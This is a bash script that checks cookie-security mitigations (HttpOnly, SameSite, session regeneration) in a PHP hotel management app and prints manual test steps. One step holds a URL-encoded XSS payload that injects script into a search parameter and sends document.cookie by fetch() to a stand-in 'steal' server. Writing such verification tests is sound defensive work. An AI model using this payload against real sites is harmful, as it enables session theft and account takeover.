#!/bin/bash

echo "=========================================="
echo "Cookie Security Mitigation Verification"
echo "=========================================="
echo ""

echo "Test 1: Check if session_config.php exists..."
if [ -f "includes/session_config.php" ]; then
    echo "✓ session_config.php found"
else
    echo "✗ session_config.php NOT found"
fi
echo ""

echo "Test 2: Check if files use secure session configuration..."
files_to_check=("index.php" "home.php" "logout.php" "admin/admin.php" "admin/roombook.php" "admin/room_booking.php")

for file in "${files_to_check[@]}"; do
    if [ -f "$file" ]; then
        if grep -q "require_once.*session_config.php" "$file"; then
            echo "✓ $file includes session_config.php"
        else
            echo "✗ $file does NOT include session_config.php"
        fi
        
        if grep -q "startSecureSession" "$file"; then
            echo "  ✓ $file calls startSecureSession()"
        else
            echo "  ✗ $file does NOT call startSecureSession()"
        fi
    fi
done
echo ""

echo "Test 3: Check session_config.php for security settings..."
if grep -q "httponly.*true" includes/session_config.php; then
    echo "✓ HttpOnly flag is set"
else
    echo "✗ HttpOnly flag NOT found"
fi

if grep -q "samesite.*Strict" includes/session_config.php; then
    echo "✓ SameSite=Strict is set"
else
    echo "✗ SameSite NOT found"
fi

if grep -q "session_regenerate_id" includes/session_config.php; then
    echo "✓ Session ID regeneration implemented"
else
    echo "✗ Session ID regeneration NOT found"
fi
echo ""

echo "=========================================="
echo "Manual Testing Instructions:"
echo "=========================================="
echo ""
echo "1. Verify Cookie Attributes:"
echo "   - Login to the system"
echo "   - Open DevTools (F12) → Application/Storage → Cookies"
echo "   - Check PHPSESSID cookie attributes:"
echo "     * HttpOnly: Should be ✓"
echo "     * Secure: Should be ✓ (or false for HTTP localhost)"
echo "     * SameSite: Should be 'Strict'"
echo ""
echo "2. Test JavaScript Cookie Access:"
echo "   - While logged in, open browser console (F12)"
echo "   - Run: console.log(document.cookie);"
echo "   - Expected: Empty string (cookie protected by HttpOnly) ✓"
echo ""
echo "3. Test Cookie Theft via XSS:"
echo "   - Visit: http://localhost:8080/Hotel-Management-System/admin/room_booking.php?search=%3Cscript%3Efetch('http://127.0.0.1:8000/steal?c='%20%2B%20document.cookie)%3B%3C/script%3E"
echo "   - Check attacker server (if running)"
echo "   - Expected: Empty string (no cookie stolen) ✓"
echo ""

